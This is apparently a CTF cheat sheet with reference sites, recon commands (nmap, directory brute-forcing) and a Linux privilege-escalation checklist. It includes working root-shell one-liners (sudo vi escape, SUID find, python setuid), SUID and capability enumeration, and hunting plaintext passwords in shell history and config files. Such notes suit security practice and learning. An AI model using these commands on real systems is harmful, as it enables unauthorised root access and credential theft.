### you should usage command and sites while solving CTF for fast.
## What are sites ? 

1- GTFBins =  A must-read guide showing how standard binaries with SUID or sudo permissions can be turned into a root shell.

2- HackTricks = The most comprehensive wiki on Linux privilege escalation, kernel vulnerabilities and misconfigurations

3- PayloadALLofThinks = Ready-made payloads and methodologies, particularly for file reading (LFI) and privilege escalation.

## Recon 
```bash
# Basic port and service scan (Full TCP, Version, Scripts, OS)
nmap -p- -sS -sV -sC -A -O <TARGET_IP> -T4

# Directory brute-force (Web)
dirsearch -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt

# System Enumeration (After gaining initial shell)
whoami; id; sudo -l; uname -a; cat /etc/os-release; env
```
## Privilege Escalation 
you can to write in order of for privilege escelation on linux machine : 
```bash
# List commands the current user can run with sudo
sudo -l

If the output is something like (ALL) NOPASSWD: /usr/bin/vi, look up the escape method for vi in GTFOBins. For example: sudo vi -c “:!/bin/sh”.

# Find binaries with SUID bit set (runs as root)
find / -perm -4000 -type f 2>/dev/null

# Find binaries with both SUID and SGID
find / -perm -6000 -type f 2>/dev/null

If the list contains non-standard files such as nmap, vim, find or cp, check GTFOBins for the exploit method. For example, SUID find: find . -exec /bin/sh -p \; -quit.

# Search for files with assigned capabilities
getcap -r / 2>/dev/null

Privileges such as `cap_setuid` or `cap_sys_admin` can help you gain root access using Python or Perl. For example: `python3 -c “import os; os.setuid(0); os.system(‘/bin/bash’)”`.
```

## Scheduled Tasks (Cron Jobs)

```bash
# List system-wide cron jobs
cat /etc/crontab
ls -la /etc/cron.*

# List current user's cron jobs
crontab -l

# Monitor processes in real-time to catch hidden root cron jobs
# (Requires uploading pspy to the target)
./pspy64
```

Linux Kernel Version: Check the kernel version using `uname -a`. Older versions (e.g., 3.13, 4.4) may have known LPE (Local Privilege Escalation) CVEs. Search for them using `searchsploit`.

Password Hunting: Search for plaintext passwords in `history`, `~/.bash_history`, `~/.mysql_history`, configuration files (`config.php`, `wp-config.php`), and environment variables (`env`).

Group Memberships: Use the `id` command to check which groups you belong to. Groups such as `docker`, `lxd`, and `disk` can grant direct root access.

Services and Processes: Use `ps aux` to examine running processes. Are there any outdated or vulnerable services? Also, use `systemctl list-units` to check active services.

File Permissions: Use `find / -writable -type d` to find writable directories. If files in these directories are read by a script run by root (e.g., a log file), you can perform a PATH hijacking or symlink attack.

